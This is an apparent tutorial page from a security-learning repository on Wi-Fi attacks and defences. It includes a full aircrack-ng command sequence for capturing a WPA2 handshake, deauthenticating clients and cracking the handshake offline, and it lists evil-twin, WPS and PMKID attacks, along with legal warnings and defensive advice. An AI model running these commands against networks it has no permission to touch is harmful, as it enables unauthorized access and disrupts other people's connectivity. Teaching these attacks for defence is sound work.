![banner](https://capsule-render.vercel.app/api?type=rect&color=0:8E44AD,100:5B2C6F&height=100&section=header&text=Wireless%20%26%20Wi-Fi%20Security&fontSize=28&fontColor=ffffff)

[← Back to Academy home](../README.md)

Attacking and defending the radio layer — Wi-Fi, and the attacks that work when you're physically near a target rather than on its wired network.

> ⚠️ **Attack only your own networks.** Capturing or deauthenticating other people's Wi-Fi is illegal in nearly every country, even passively. Buy a cheap router to practice on, or use a dedicated lab AP.

## 🧠 Why Wireless Is Its Own Domain

Wi-Fi security is cryptography plus radio plus protocol quirks. The attacks don't look like anything in the web or network tracks — you're capturing handshakes out of the air, cracking them offline, and exploiting how clients *choose* networks. It needs specific hardware (a wireless adapter that supports monitor mode and packet injection) that regular laptops don't ship with.

## 🔑 The Core Attacks

### WPA2 handshake capture & crack

```bash
# put the adapter in monitor mode
airmon-ng start wlan0

# find your target network & its channel
airodump-ng wlan0mon

# capture the 4-way handshake (optionally deauth a client to force a reconnect — your AP only)
airodump-ng -c <channel> --bssid <AP_MAC> -w capture wlan0mon
aireplay-ng --deauth 5 -a <AP_MAC> wlan0mon

# crack the captured handshake offline
aircrack-ng capture.cap -w rockyou.txt
```

### Other classes to understand

- **Evil Twin / Rogue AP** — a fake AP mimicking a real one, to harvest credentials (phishing meets radio)
- **WPS attacks** — brute-forcing the WPS PIN where it's enabled
- **PMKID attack** — capturing crackable material without even needing a connected client
- **Karma / known-beacon** — exploiting how devices probe for remembered networks

## 🛠️ Tools

| Tool | What it does |
| --- | --- |
| [Aircrack-ng suite](https://www.aircrack-ng.org/) | The standard — capture, deauth, crack |
| [Wifite](https://github.com/derv82/wifite2) | Automates the common attacks against your own targets |
| [hcxtools](https://github.com/ZerBea/hcxtools) | PMKID capture and conversion for hashcat |
| [Kismet](https://www.kismetwireless.net/) | Wireless detection, sniffing, and surveying |
| hashcat | Crack captured handshakes on a GPU (mode 22000) |

## 📚 Free Learning

| Resource | Why it matters |
| --- | --- |
| [Aircrack-ng docs & tutorials](https://www.aircrack-ng.org/documentation.html) | Free, official, thorough |
| [TryHackMe Wi-Fi rooms](https://tryhackme.com/) | Free guided practice |
| [HackTricks — Pentesting Wifi](https://book.hacktricks.xyz/generic-methodologies-and-resources/pentesting-wifi) | Free per-attack reference |

## 🛡️ The Defensive Side

Use WPA3 where possible, a long random passphrase (kills offline cracking), disable WPS, and enable management-frame protection (stops deauth attacks). Knowing the attacks is what lets you advise on these.

---
[← Back to Academy home](../README.md)
